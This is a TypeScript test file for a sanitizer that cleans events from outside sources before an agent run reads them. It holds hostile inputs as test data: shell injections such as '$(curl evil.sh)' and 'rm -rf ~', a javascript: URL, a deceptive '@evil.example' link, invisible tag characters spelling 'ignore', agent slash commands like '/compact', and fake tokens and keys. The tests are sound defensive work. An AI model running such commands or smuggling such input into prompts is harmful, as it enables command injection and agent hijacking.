import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { checkEvent, cleanNote, isEventName, type CheckedEvent } from "../../../src/runs/triggers/event.js";

// Other people write the items a source reads, so sous checks every field of an event before a
// run sees it. Only args.event.text carries their words, and nothing else can carry a command.

const good = {
  id: "gh-acme/api-pr-7-opened",
  key: "github/acme/api/pr/7",
  kind: "opened",
  at: "2026-11-26T10:00:00Z",
  url: "https://github.com/acme/api/pull/7",
  actor: { name: "alex", trust: "self" },
  item: { number: 7, draft: false, branch: "fix/login", labels: ["bug", "p1"] },
  text: { title: "Fix the login", body: "It fails on Safari." },
};

const checked = (raw: unknown): CheckedEvent => {
  const result = checkEvent(raw);
  if ("error" in result) throw new Error(result.error);
  return result.event;
};

describe("checkEvent", () => {
  it("keeps a good event as it is", () => {
    assert.deepEqual(checked(good), good);
  });

  it("refuses an event whose key, id, kind or time is wrong", () => {
    for (const [field, value] of [
      ["key", "github acme"],
      ["key", ""],
      ["key", "x".repeat(201)],
      ["id", "$(id)"],
      ["kind", undefined],
      ["at", "yesterday"],
      ["at", "2026-13-45T99:99:00Z"],
    ] as const) {
      const result = checkEvent({ ...good, [field]: value });
      assert.ok("error" in result, `${field} = ${String(value)} is refused`);
      assert.match(result.error, new RegExp(`event's ${field}`));
    }
    assert.ok("error" in checkEvent("not an object"));
  });

  it("turns shell characters in item values into _, so a branch name can never run", () => {
    const event = checked({ ...good, item: { branch: "$(curl evil.sh)", other: "a;rm -rf ~|b`id`", dash: "--force", list: ["ok", "$(x)", ["nested"], { a: 1 }] } });
    assert.equal(event.item.branch, "__curl_evil.sh_");
    assert.equal(event.item.other, "a_rm_-rf___b_id_");
    assert.equal(event.item.dash, "_-force", "a leading dash cannot become a flag");
    assert.deepEqual(event.item.list, ["ok", "__x_"], "nested lists and objects are left out");
  });

  it("cleans the names of item and text fields, and keeps at most 100 of each", () => {
    const many = Object.fromEntries(Array.from({ length: 150 }, (_, index) => [`f${index}`, index]));
    const event = checked({ ...good, item: { ...many }, text: { "bad name;": "x" } });
    assert.equal(Object.keys(event.item).length, 100);
    assert.deepEqual(Object.keys(event.text), ["bad_name_"]);
  });

  it("drops a number below zero, whose - could read as an option", () => {
    assert.deepEqual(checked({ ...good, item: { count: -5, zero: 0, list: [-1, 2, "x"] } }).item, { zero: 0, list: [2, "x"] });
  });

  it("drops values that are not text, numbers or true and false", () => {
    const event = checked({ ...good, item: { n: Number.NaN, f: Infinity, o: { a: 1 }, z: null, ok: 3 }, text: { n: 5, ok: "y" } });
    assert.deepEqual(event.item, { ok: 3 });
    assert.deepEqual(event.text, { ok: "y" });
  });

  it("leaves out a URL that is not https or carries odd characters", () => {
    for (const url of ["http://github.com/x", "javascript:alert(1)", "https://x.test/a b", "https://x.test/<script>", 7]) {
      assert.equal(checked({ ...good, url }).url, undefined, String(url));
    }
    assert.equal(checked({ ...good, url: "https://x.test/a?b=c%20d" }).url, "https://x.test/a?b=c%20d");
  });

  it("leaves out a URL with a name before an @ in its host part, or a credential in it", () => {
    const secret = "ghp_abcdefghijklmnopqrstuvwxyz0123456789";
    for (const url of [`https://ci.example.com/job/1?token=${secret}`, `https://bot:${secret}@ci.example.com/job/1`, "https://github.com@evil.example/acme/api/pull/12"]) {
      assert.equal(checked({ ...good, url }).url, undefined, url);
    }
    assert.equal(checked({ ...good, url: "https://x.test/@acme/api?ref=main#top" }).url, "https://x.test/@acme/api?ref=main#top");
  });

  it("reads an unknown trust as unknown, and keeps the brackets of a bot's name", () => {
    assert.deepEqual(checked({ ...good, actor: { name: "dependabot[bot]", trust: "owner" } }).actor, { name: "dependabot[bot]", trust: "unknown" });
    assert.deepEqual(checked({ ...good, actor: undefined }).actor, { trust: "unknown" });
    assert.deepEqual(checked({ ...good, actor: { name: "a b$(c)", trust: "member" } }).actor, { name: "a%20b%24%28c%29", trust: "member" });
    assert.deepEqual(checked({ ...good, actor: { name: "-x_%", trust: "member" } }).actor, { name: "%2Dx_%25", trust: "member" });
    const cut = checked({ ...good, actor: { name: `${"a".repeat(195)}ö`, trust: "member" } }).actor.name!;
    assert.equal(cut, `${"a".repeat(195)}%%`, "a cut never splits an escape, and ends in %%");
  });

  it("cuts the longest text until the whole event is under 100 KB", () => {
    const event = checked({ ...good, text: { title: "short", body: "a".repeat(19_000), more: "b".repeat(19_000), extra: "c".repeat(19_000), last: "d".repeat(19_000), five: "e".repeat(19_000), six: "f".repeat(19_000) } });
    assert.ok(Buffer.byteLength(JSON.stringify(event)) <= 100_000);
    assert.equal(event.text.title, "short");
  });

  it("drops the largest item fields when the item alone is over 100 KB", () => {
    const item = Object.fromEntries(Array.from({ length: 100 }, (_, index) => [`f${index}`, Array.from({ length: 100 }, () => "x".repeat(200))]));
    const event = checked({ ...good, item: { number: 7, ...item }, text: { body: "y".repeat(20_000) } });
    assert.ok(Buffer.byteLength(JSON.stringify(event)) <= 100_000, `${Buffer.byteLength(JSON.stringify(event))} bytes`);
    assert.equal(event.text.body, "", "the text goes first");
    assert.equal(event.item.number, 7, "the small fields stay");
    assert.ok(Object.keys(event.item).length < 100);
  });

  it("drops no more item fields than it must, as it counts the size while it cuts", () => {
    const item = Object.fromEntries(Array.from({ length: 100 }, (_, index) => [`f${index}`, Array.from({ length: 100 }, () => "x".repeat(200))]));
    const event = checked({ ...good, item: { number: 7, ...item }, text: { body: "y".repeat(20_000) } });
    const size = Buffer.byteLength(JSON.stringify(event));
    assert.ok(size <= 100_000 && size > 100_000 - 20_500, `${size} bytes: each field is about 20 KB, so one field less would do`);
  });

  it("checks an event of 6 MB in well under a second", () => {
    const text: Record<string, string> = {};
    const item: Record<string, string[]> = {};
    for (let index = 0; index < 100; index++) {
      text[`t${index}`] = "\u20ac".repeat(40_000);
      item[`i${index}`] = Array(100).fill("a".repeat(200));
    }
    const started = Date.now();
    const event = checked({ ...good, text, item });
    const took = Date.now() - started;
    assert.ok(Buffer.byteLength(JSON.stringify(event)) <= 100_000);
    assert.ok(took < 1000, `one event took ${took} ms to check`);
  });

  it("keeps a field named __proto__ out, so no event sets the prototype of its item or text", () => {
    const raw = JSON.parse('{"id":"a","key":"k/1","kind":"matched","at":"2026-11-26T10:00:00Z","item":{"__proto__":["x"],"ok":1},"text":{"__proto__":"y","body":"z"}}');
    const event = checked(raw);
    assert.equal(Object.getPrototypeOf(event.item), Object.prototype);
    assert.equal(Object.getPrototypeOf(event.text), Object.prototype);
    assert.deepEqual(event.item, { ok: 1 });
    assert.deepEqual(event.text, { body: "z" });
  });
});

describe("a private key that crosses the first cut", () => {
  // The body of a 4096-bit RSA key is about 3,200 base64 characters in lines of 64.
  const body = Array.from({ length: 50 }, (_, i) => `MIIJKAIBAAKCAgEA${String(i).padStart(2, "0")}`.padEnd(64, "q")).join("\n");
  const key = `-----BEGIN RSA PRIVATE KEY-----\n${body}\n-----END RSA PRIVATE KEY-----`;

  it("is hidden whole in a note, also when its END line falls after the first cut", () => {
    const why = `could not parse /etc/acme/source.conf: ${"x".repeat(960)} ${key}`;
    assert.ok(why.indexOf("-----BEGIN") < 2000 && why.indexOf("-----END") > 4000);
    assert.ok(!cleanNote(why).includes("MIIJKAIBAAKCAgEA"));
    const small = `-----BEGIN PRIVATE KEY-----\n${body.slice(0, 1700)}\n-----END PRIVATE KEY-----`;
    assert.ok(!cleanNote(`${"\u200b".repeat(3000)}${small}`).includes("MIIJKAIBAAKCAgEA"));
  });

  it("is hidden whole in an event's text that hidden characters push across the cut", () => {
    const text = checked({ ...good, text: { body: `${"\u200b".repeat(39_000)}${key}` } }).text.body!;
    assert.ok(!text.includes("MIIJKAIBAAKCAgEA"), text.slice(0, 100));
  });
});

describe("the error of a bad event", () => {
  it("quotes the bad value on one line with no hidden character", () => {
    const bad = checkEvent({ key: "x\u2028trigger fix: started\u202e\u009b31m", id: "a", kind: "matched", at: "2026-11-26T10:00:00Z" });
    assert.ok("error" in bad);
    assert.doesNotMatch(bad.error, /[\u2028\u2029\u202e\u0080-\u009f\n]/);
    assert.match(bad.error, /trigger fix: started/);
  });
});

describe("the text of an event", () => {
  const body = (text: string) => checked({ ...good, text: { body: text } }).text.body;

  it("loses control characters, the characters that turn text around, and tag characters", () => {
    assert.equal(body("a\u0000b\u0007c\nd\te\u001b[31m"), "abc\nd\te[31m");
    assert.equal(body("safe\u202eevil\u2066x\u2069"), "safeevilx");
    const hidden = [..."ignore"].map((letter) => String.fromCodePoint(0xe0000 + letter.charCodeAt(0))).join("");
    assert.equal(body(`hello${hidden}world`), "helloworld");
  });

  it("hides credentials and is cut to 20,000 characters", () => {
    assert.equal(body("token ghp_abcdefghijklmnopqrstuvwxyz0123 here"), "token [REDACTED] here");
    assert.equal(body("x".repeat(30_000)).length, 20_000);
  });

  it("loses zero-width characters, the marks of direction and variation selectors, which hide words", () => {
    assert.equal(body("a\u200bb\u200ec\u200fd\u2060e\ufeff"), "abcde");
    const smuggled = [...[1, 2, 3]].map((n) => String.fromCodePoint(0xe0100 + n)).join("");
    assert.equal(body(`ok\ufe0f${smuggled}!`), "ok!");
  });

  it("loses every character Unicode shows as nothing, such as fillers and the Mongolian variation selectors", () => {
    const hidden = ["\u034f", "\u115f", "\u1160", "\u180b", "\u180f", "\u3164", "\uffa0", "\ufff9", "\u{1d173}", "\u{e0080}", "\u{e01f0}"];
    for (const char of hidden) assert.equal(body(`a${char}b`), "ab", `U+${char.codePointAt(0)!.toString(16)}`);
    assert.equal(body("café, naïve, 日本語, emoji 😀, line\nbreak and\ttab"), "café, naïve, 日本語, emoji 😀, line\nbreak and\ttab");
  });

  it("cleans 40,000 characters built to make the redaction backtrack in well under a second", () => {
    for (const unit of ["token.", "a.", "secret-", "https:", "x-y."]) {
      const started = Date.now();
      body(unit.repeat(Math.ceil(40_000 / unit.length)));
      assert.ok(Date.now() - started < 1000, `${unit} took ${Date.now() - started} ms`);
    }
  });

  it("keeps version numbers, file names, domains and commit hashes, and hides a signed token", () => {
    const text = "Bump react to 18.3.1 in src/app.test.ts on www.example.com at 3f2a9c1d8e7b6a5f4e3d2c1b0a9f8e7d6c5b4a39";
    assert.equal(body(text), text);
    assert.equal(body("auth eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc_DEF-123 end"), "auth [REDACTED] end");
  });

  it("hides a credential that the cut at 20,000 characters would split", () => {
    const text = body(`${"x".repeat(19_995)} ghp_abcdefghijklmnopqrstuvwxyz0123`);
    assert.ok(!text.includes("ghp_"), text.slice(-20));
  });

  it("never cuts a character made of two UTF-16 units in half", () => {
    const cutText = body(`${"x".repeat(19_999)}😀and more`);
    assert.equal(cutText, "x".repeat(19_999));
    assert.ok(!/[\uD800-\uDBFF]$/.test(cutText));
  });
});

describe("the words of an event", () => {
  it("turns a leading + of an item value into _, as it does a leading -", () => {
    assert.deepEqual(checked({ ...good, item: { a: "+x", b: "-y", c: "a+b" } }).item, { a: "_x", b: "_y", c: "a+b" });
  });

  it("turns a leading # of an item value, a field name and an author's name into something no shell reads as a comment", () => {
    const event = checked({ ...good, actor: { name: "#me", trust: "member" }, item: { branch: "#skip", "#name": 1, list: ["#a", "b#c"] } });
    assert.deepEqual(event.item, { branch: "_skip", _name: 1, list: ["_a", "b#c"] });
    assert.equal(event.actor.name, "%23me");
  });
});

describe("an event sous checked before", () => {
  it("comes out the same when checked again, with its author's name as written", () => {
    const once = checked({ ...good, actor: { name: "Jane Doe #1%", trust: "member" }, item: { branch: "#x", list: ["-a"] }, text: { body: "a\u200bb token=abcdef123456" } });
    assert.equal(once.actor.name, "Jane%20Doe%20#1%25");
    const again = checkEvent(once, "checked");
    assert.ok("event" in again);
    assert.deepEqual(again.event, once);
  });

  it("still writes a name that is not in the written form", () => {
    const again = checkEvent({ ...good, actor: { name: "-Jane Doe", trust: "member" } }, "checked");
    assert.ok("event" in again);
    assert.equal(again.event.actor.name, "%2DJane%20Doe");
  });
});

describe("isEventName", () => {
  it("takes letters, digits and . _ - / : @ # +, 1 to 200 of them, and no - + # or / first", () => {
    assert.ok(isEventName("linear/ENG-12"));
    assert.ok(isEventName("github/acme/api/pr/7#c:1+@x"));
    for (const bad of ["", "a b", "a;b", "a$b", "é", 7, undefined, "x".repeat(201), "-rf", "+x", "#skip", "/compact"]) assert.equal(isEventName(bad), false, String(bad));
  });
});

describe("a leading / in outside words", () => {
  const raw = { id: "linear-1", key: "linear/issue/1", kind: "matched", at: "2026-11-26T10:00:00Z", actor: { name: "/compact", trust: "member" }, item: { labels: ["/review", "ok/x"], state: "/compact" }, text: { title: "/compact keeps its slash in text" } };

  it("becomes _ in an item value and %2F in an author's name, so no prompt that starts with one runs a slash command", () => {
    const result = checkEvent(raw);
    assert.ok("event" in result);
    assert.deepEqual(result.event.item, { labels: ["_review", "ok/x"], state: "_compact" });
    assert.equal(result.event.actor.name, "%2Fcompact");
    assert.equal(result.event.text.title, "/compact keeps its slash in text");
    const again = checkEvent(result.event, "checked");
    assert.ok("event" in again);
    assert.deepEqual(again.event, result.event, "a second check changes nothing");
    const kept = checkEvent({ ...raw, actor: { name: "/compact", trust: "member" } }, "checked");
    assert.ok("event" in kept);
    assert.equal(kept.event.actor.name, "%2Fcompact", "a claim's name that starts with / is written again");
  });

  it("makes a key, an id or a kind a source error", () => {
    for (const field of ["key", "id", "kind"]) {
      const result = checkEvent({ ...raw, [field]: "/compact" });
      assert.ok("error" in result && result.error.includes("not starting with - + # or /"), field);
    }
  });
});

describe("zero-width padding in front of a credential", () => {
  // The padding counts toward the first cut and then goes, so the cut falls inside the password.
  const secret = "https://admin:hunter2supersecretpassword@db.example.com";
  const zw = "​";

  it("leaves no part of a URL password in an event's text", () => {
    const whole = checkEvent({ key: "k", id: "1", kind: "pr", at: "2026-01-01T00:00:00Z", actor: { trust: "outside" }, text: { body: "x " + secret } });
    assert.ok("event" in whole && !whole.event.text.body!.includes("hunter2"), "a whole one is redacted");
    const body = zw.repeat(30_000) + "a".repeat(10_000 - 30) + " " + secret;
    const result = checkEvent({ key: "k", id: "1", kind: "pr", at: "2026-01-01T00:00:00Z", actor: { trust: "outside" }, text: { body } });
    assert.ok("event" in result);
    assert.ok(!result.event.text.body!.includes("hunter2"), `the text keeps ${result.event.text.body!.slice(-40)}`);
    assert.ok(result.event.text.body!.startsWith("a".repeat(100)), "the words before it stay");
  });

  it("leaves no part of a URL password in a note", () => {
    assert.ok(!cleanNote("x " + secret).includes("hunter2"), "a whole one is redacted");
    const out = cleanNote(zw.repeat(3_000) + "a".repeat(1_000 - 30) + " " + secret);
    assert.ok(!out.includes("hunter2"), `the note keeps ${out.slice(-40)}`);
    assert.ok(out.startsWith("a".repeat(100)), "the words before it stay");
  });

  it("leaves no part of a credential in a note padded with line breaks, which fold into one space", () => {
    for (const pad of ["\n", "\t", "\u2028"]) {
      const out = cleanNote(pad.repeat(4_000 - 23) + "x " + secret);
      assert.ok(!out.includes("hunter2"), `the note keeps ${JSON.stringify(out.slice(-40))}`);
    }
    const jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJyb290In0.c2lnbmF0dXJlc2lnbmF0dXJl";
    const out = cleanNote("\u2029".repeat(4_000 - 40) + jwt);
    assert.ok(!out.includes("eyJzdWIiOiJhZG1pbi"), `the note keeps ${JSON.stringify(out)}`);
  });
});
